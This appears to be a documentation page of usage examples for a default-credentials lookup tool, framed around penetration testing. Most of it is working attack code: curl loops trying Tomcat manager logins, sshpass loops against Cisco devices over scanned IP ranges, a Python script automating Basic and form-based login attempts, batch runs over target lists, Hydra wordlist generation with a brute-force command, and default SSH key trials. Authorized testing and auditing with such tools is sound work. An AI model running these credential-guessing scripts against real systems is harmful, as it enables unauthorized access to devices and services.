# Usage Examples

Practical, real-world examples for using the DefaultCreds-cheat-sheet in various scenarios.

## Table of Contents

1. [Basic Usage](#basic-usage)
2. [Penetration Testing Scenarios](#penetration-testing-scenarios)
3. [Automation Examples](#automation-examples)
4. [Data Analysis](#data-analysis)
5. [Custom Scripts](#custom-scripts)
6. [Common Workflows](#common-workflows)

## Basic Usage

### Example 1: First Time Setup and Search

**Scenario**: You've just cloned the repository and want to search for default Tomcat credentials.

```bash
# Clone the repository
git clone https://github.com/ihebski/DefaultCreds-cheat-sheet.git
cd DefaultCreds-cheat-sheet

# Install dependencies
pip install -r requirements.txt

# First search (will download and build database)
python3 creds search tomcat
```

**Expected Output**:
```
[+] Download database...
+----------------------------------+------------+------------+
| Product                          |  username  |  password  |
+----------------------------------+------------+------------+
| apache tomcat (web)              |   tomcat   |   tomcat   |
| apache tomcat (web)              |   admin    |   admin    |
| apache tomcat (web)              |   root     |   root     |
...
+----------------------------------+------------+------------+
```

### Example 2: Quick Credential Lookup

**Scenario**: During a pentest, you discover a Cisco device and need credentials quickly.

```bash
python3 creds search cisco
```

**Use Case**: Rapid credential lookup during time-sensitive engagements.

### Example 3: Searching by Access Type

**Scenario**: You want to find all web interface default credentials.

```bash
python3 creds search "web"
```

**Alternative using grep**:
```bash
grep "(web)" DefaultCreds-Cheat-Sheet.csv
```

## Penetration Testing Scenarios

### Scenario 1: Web Application Pentest

**Objective**: Test a web application for default admin credentials.

**Step 1**: Identify the technology stack
```bash
# Use Nmap or WhatWeb
whatweb http://target.com
# Output: Apache Tomcat/9.0.x
```

**Step 2**: Search for credentials
```bash
python3 creds search tomcat
```

**Step 3**: Document and test each credential pair
```bash
# Create a test script
cat > test_tomcat.sh << 'EOF'
#!/bin/bash
TARGET="$1"
while IFS=, read -r product username password; do
    echo "Testing: $username / $password"
    curl -u "$username:$password" "http://$TARGET/manager/html" -s | grep -q "Tomcat Web Application Manager" && echo "[+] SUCCESS: $username:$password"
done < tomcat_creds.txt
EOF

chmod +x test_tomcat.sh
./test_tomcat.sh target.com
```

### Scenario 2: Network Device Audit

**Objective**: Audit network infrastructure for devices with default credentials.

**Step 1**: Scan the network
```bash
nmap -p 22,23,80,443 -sV 192.168.1.0/24 -oG network_scan.txt
```

**Step 2**: Identify device types
```bash
grep "Cisco" network_scan.txt
grep "Juniper" network_scan.txt
```

**Step 3**: Get default credentials
```bash
python3 creds search cisco > cisco_defaults.txt
python3 creds search juniper > juniper_defaults.txt
```

**Step 4**: Test systematically (with authorization!)
```bash
# Example for SSH
for ip in $(cat cisco_ips.txt); do
    echo "Testing $ip"
    python3 creds search cisco | grep -oP '(?<=username  | ).*?(?= )' | while read user; do
        # Test SSH connection
        sshpass -p "cisco" ssh -o StrictHostKeyChecking=no "$user@$ip" "show version" 2>/dev/null && echo "[+] $ip - $user:cisco"
    done
done
```

### Scenario 3: IoT Device Assessment

**Objective**: Test IP cameras for default credentials.

**Step 1**: Discover cameras
```bash
nmap -p 80,443,8080,8081 --script http-title 192.168.1.0/24 | grep -i camera
```

**Step 2**: Identify brands
```bash
# Look for common camera brands
python3 creds search axis
python3 creds search hikvision
python3 creds search dahua
```

**Step 3**: Create credential lists
```bash
# Extract to files for automated testing
python3 << EOF
from tinydb import TinyDB, where
from tinydb.storages import JSONStorage
from tinydb.middlewares import CachingMiddleware

db = TinyDB('DefaultCreds_db.json', storage=CachingMiddleware(JSONStorage))

for brand in ['axis', 'hikvision', 'dahua']:
    results = db.search(where('product').search(brand))
    with open(f'{brand}_creds.txt', 'w') as f:
        for r in results:
            f.write(f"{r['username']}:{r['password']}\n")

db.close()
EOF
```

## Automation Examples

### Example 1: Automated Credential Testing Script

```python
#!/usr/bin/env python3
"""
Automated credential testing script
Usage: python3 auto_test.py <target> <product>
"""

import sys
import requests
from tinydb import TinyDB, where
from tinydb.storages import JSONStorage
from tinydb.middlewares import CachingMiddleware
from urllib.parse import urljoin

def test_http_basic_auth(target, username, password):
    """Test HTTP Basic Authentication"""
    try:
        url = urljoin(f"http://{target}", "/admin")
        response = requests.get(url, auth=(username, password), timeout=5)
        return response.status_code == 200
    except:
        return False

def test_form_auth(target, username, password, login_path="/login"):
    """Test form-based authentication"""
    try:
        url = urljoin(f"http://{target}", login_path)
        data = {'username': username, 'password': password}
        response = requests.post(url, data=data, timeout=5)
        # Check for success indicators
        return 'dashboard' in response.text.lower() or response.status_code == 302
    except:
        return False

def main(target, product_keyword):
    # Load credentials
    db = TinyDB('DefaultCreds_db.json', storage=CachingMiddleware(JSONStorage))
    credentials = db.search(where('product').search(product_keyword.lower()))

    print(f"[*] Testing {len(credentials)} credentials on {target}")
    print(f"[*] Product filter: {product_keyword}")
    print("-" * 60)

    successful = []

    for cred in credentials:
        username = cred['username'].replace('<blank>', '').replace('<BLANK>', '')
        password = cred['password'].replace('<blank>', '').replace('<BLANK>', '')

        print(f"[*] Testing {cred['product']}: {username}/{password}")

        # Try HTTP Basic Auth
        if test_http_basic_auth(target, username, password):
            result = f"[+] SUCCESS (Basic Auth): {username}:{password}"
            print(result)
            successful.append(result)
            continue

        # Try Form Auth
        if test_form_auth(target, username, password):
            result = f"[+] SUCCESS (Form Auth): {username}:{password}"
            print(result)
            successful.append(result)

    db.close()

    # Summary
    print("\n" + "=" * 60)
    print(f"[*] Testing complete: {len(successful)} successful authentications")
    for s in successful:
        print(s)

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print("Usage: python3 auto_test.py <target> <product>")
        print("Example: python3 auto_test.py 192.168.1.1 tomcat")
        sys.exit(1)

    main(sys.argv[1], sys.argv[2])
```

**Usage**:
```bash
python3 auto_test.py 192.168.1.100 tomcat
```

### Example 2: Batch Testing Multiple Targets

```bash
#!/bin/bash
# batch_test.sh - Test multiple targets for default credentials

TARGETS_FILE="$1"
PRODUCT="$2"

if [ ! -f "$TARGETS_FILE" ] || [ -z "$PRODUCT" ]; then
    echo "Usage: $0 <targets-file> <product>"
    exit 1
fi

echo "[*] Starting batch testing"
echo "[*] Product: $PRODUCT"
echo "[*] Targets: $(wc -l < $TARGETS_FILE)"

while read target; do
    echo ""
    echo "========================================="
    echo "[*] Testing $target"
    echo "========================================="
    python3 auto_test.py "$target" "$PRODUCT"
done < "$TARGETS_FILE"

echo ""
echo "[*] Batch testing complete"
```

**Usage**:
```bash
# Create targets file
cat > targets.txt << EOF
192.168.1.100
192.168.1.101
192.168.1.102
EOF

# Run batch test
./batch_test.sh targets.txt tomcat
```

### Example 3: Integration with Hydra

```bash
#!/bin/bash
# hydra_helper.sh - Generate Hydra credential lists from DefaultCreds

PRODUCT="$1"

if [ -z "$PRODUCT" ]; then
    echo "Usage: $0 <product>"
    exit 1
fi

# Generate username and password lists
python3 << EOF
from tinydb import TinyDB, where
from tinydb.storages import JSONStorage
from tinydb.middlewares import CachingMiddleware

db = TinyDB('DefaultCreds_db.json', storage=CachingMiddleware(JSONStorage))
results = db.search(where('product').search('$PRODUCT'.lower()))

usernames = set()
passwords = set()

for r in results:
    user = r['username'].replace('<blank>', '').replace('<BLANK>', '')
    pwd = r['password'].replace('<blank>', '').replace('<BLANK>', '')

    if user:
        usernames.add(user)
    if pwd:
        passwords.add(pwd)

with open('${PRODUCT}_users.txt', 'w') as f:
    f.write('\n'.join(sorted(usernames)))

with open('${PRODUCT}_passwords.txt', 'w') as f:
    f.write('\n'.join(sorted(passwords)))

db.close()

print(f"Created {len(usernames)} usernames and {len(passwords)} passwords")
EOF

echo "[+] Generated credential lists:"
echo "    - ${PRODUCT}_users.txt"
echo "    - ${PRODUCT}_passwords.txt"
echo ""
echo "[*] Example Hydra usage:"
echo "    hydra -L ${PRODUCT}_users.txt -P ${PRODUCT}_passwords.txt <target> http-post-form"
```

**Usage**:
```bash
./hydra_helper.sh tomcat

# Then use with Hydra
hydra -L tomcat_users.txt -P tomcat_passwords.txt 192.168.1.100 http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid"
```

## Data Analysis

### Example 1: Finding Most Common Passwords

```python
#!/usr/bin/env python3
"""Analyze most common passwords in dataset"""

import pandas as pd
from collections import Counter

# Load dataset
df = pd.read_csv('DefaultCreds-Cheat-Sheet.csv')

# Get top 20 passwords
password_counts = df['Password'].value_counts().head(20)

print("Top 20 Most Common Default Passwords:")
print("=" * 50)
for password, count in password_counts.items():
    print(f"{password:30s} : {count:4d} occurrences")
```

### Example 2: Vendor Analysis

```python
#!/usr/bin/env python3
"""Analyze credentials by vendor"""

import pandas as pd

df = pd.read_csv('DefaultCreds-Cheat-Sheet.csv')

# Extract vendor from product field
df['Vendor'] = df['Product/Vendor'].str.split('(').str[0].str.strip()

# Count by vendor
vendor_counts = df['Vendor'].value_counts().head(20)

print("Top 20 Vendors by Credential Count:")
print("=" * 50)
for vendor, count in vendor_counts.items():
    print(f"{vendor:40s} : {count:4d} entries")
```

### Example 3: Security Analysis

```python
#!/usr/bin/env python3
"""Security analysis of default credentials"""

import pandas as pd

df = pd.read_csv('DefaultCreds-Cheat-Sheet.csv')

# Analyze security issues
blank_passwords = df[df['Password'] == '<blank>'].shape[0]
blank_usernames = df[df['Username'] == '<blank>'].shape[0]
same_user_pass = df[df['Username'] == df['Password']].shape[0]
admin_admin = df[(df['Username'] == 'admin') & (df['Password'] == 'admin')].shape[0]

print("Security Analysis:")
print("=" * 50)
print(f"Total entries: {len(df)}")
print(f"Blank passwords: {blank_passwords} ({blank_passwords/len(df)*100:.1f}%)")
print(f"Blank usernames: {blank_usernames} ({blank_usernames/len(df)*100:.1f}%)")
print(f"Same username/password: {same_user_pass} ({same_user_pass/len(df)*100:.1f}%)")
print(f"admin/admin: {admin_admin}")
```

## Custom Scripts

### Example 1: SSH Key Testing Script

```bash
#!/bin/bash
# test_ssh_keys.sh - Test default SSH keys on target

TARGET="$1"
SSH_KEYS_DIR="./ssh_keys"

if [ -z "$TARGET" ]; then
    echo "Usage: $0 <target-ip>"
    exit 1
fi

echo "[*] Testing default SSH keys on $TARGET"

for keyfile in $SSH_KEYS_DIR/*.key; do
    keyname=$(basename "$keyfile" .key)
    echo "[*] Testing key: $keyname"

    # Extract username from JSON
    username=$(jq -r '.username' "${SSH_KEYS_DIR}/${keyname}.json" 2>/dev/null)

    if [ -n "$username" ] && [ "$username" != "null" ]; then
        chmod 600 "$keyfile"
        ssh -i "$keyfile" -o StrictHostKeyChecking=no -o ConnectTimeout=5 "${username}@${TARGET}" "whoami" 2>/dev/null && echo "[+] SUCCESS: $keyname with user $username"
    fi
done
```

### Example 2: Report Generator

```python
#!/usr/bin/env python3
"""Generate a credential test report"""

import json
from datetime import datetime
from tinydb import TinyDB, where
from tinydb.storages import JSONStorage
from tinydb.middlewares import CachingMiddleware

def generate_report(product, findings):
    """Generate HTML report"""

    html = f"""
    <!DOCTYPE html>
    <html>
    <head>
        <title>Default Credentials Test Report</title>
        <style>
            body {{ font-family: Arial, sans-serif; margin: 20px; }}
            h1 {{ color: #333; }}
            table {{ border-collapse: collapse; width: 100%; }}
            th, td {{ border: 1px solid #ddd; padding: 8px; text-align: left; }}
            th {{ background-color: #4CAF50; color: white; }}
            .success {{ background-color: #dff0d8; }}
            .failure {{ background-color: #f2dede; }}
        </style>
    </head>
    <body>
        <h1>Default Credentials Test Report</h1>
        <p><strong>Product:</strong> {product}</p>
        <p><strong>Date:</strong> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</p>
        <p><strong>Total Tests:</strong> {len(findings)}</p>

        <h2>Findings</h2>
        <table>
            <tr>
                <th>Status</th>
                <th>Product</th>
                <th>Username</th>
                <th>Password</th>
                <th>Notes</th>
            </tr>
    """

    for finding in findings:
        status_class = 'success' if finding['success'] else 'failure'
        status_text = 'SUCCESS' if finding['success'] else 'FAILED'

        html += f"""
            <tr class="{status_class}">
                <td>{status_text}</td>
                <td>{finding['product']}</td>
                <td>{finding['username']}</td>
                <td>{finding['password']}</td>
                <td>{finding.get('notes', '')}</td>
            </tr>
        """

    html += """
        </table>
    </body>
    </html>
    """

    with open(f'report_{product}_{datetime.now().strftime("%Y%m%d_%H%M%S")}.html', 'w') as f:
        f.write(html)

    print("[+] Report generated")

# Example usage
findings = [
    {'success': True, 'product': 'Apache Tomcat', 'username': 'admin', 'password': 'admin', 'notes': 'Default admin access'},
    {'success': False, 'product': 'Apache Tomcat', 'username': 'tomcat', 'password': 'tomcat', 'notes': 'Credentials changed'},
]

generate_report('tomcat', findings)
```

## Common Workflows

### Workflow 1: Complete Pentest Workflow

```bash
#!/bin/bash
# complete_workflow.sh - Complete credential testing workflow

TARGET_NETWORK="$1"

echo "[*] Phase 1: Network Discovery"
nmap -sV -p 22,23,80,443,8080,8443 "$TARGET_NETWORK" -oG discovered.txt

echo "[*] Phase 2: Service Identification"
grep "open" discovered.txt | awk '{print $2}' > targets.txt

echo "[*] Phase 3: Credential Collection"
python3 creds search web > web_creds.txt
python3 creds search ssh > ssh_creds.txt

echo "[*] Phase 4: Testing"
while read target; do
    echo "Testing $target"
    python3 auto_test.py "$target" web
done < targets.txt

echo "[*] Phase 5: Report Generation"
echo "Review findings and generate report"
```

### Workflow 2: Continuous Monitoring

```python
#!/usr/bin/env python3
"""Continuous monitoring for default credentials"""

import time
import subprocess
from datetime import datetime

TARGETS = ['192.168.1.100', '192.168.1.101']
PRODUCTS = ['tomcat', 'cisco', 'oracle']
CHECK_INTERVAL = 3600  # 1 hour

def check_target(target, product):
    """Check target for default credentials"""
    # Implement your checking logic here
    pass

while True:
    print(f"[{datetime.now()}] Running credential check")

    for target in TARGETS:
        for product in PRODUCTS:
            check_target(target, product)

    print(f"[{datetime.now()}] Sleeping for {CHECK_INTERVAL} seconds")
    time.sleep(CHECK_INTERVAL)
```

---

**Last Updated**: 2025-11-16
**Version**: 1.0
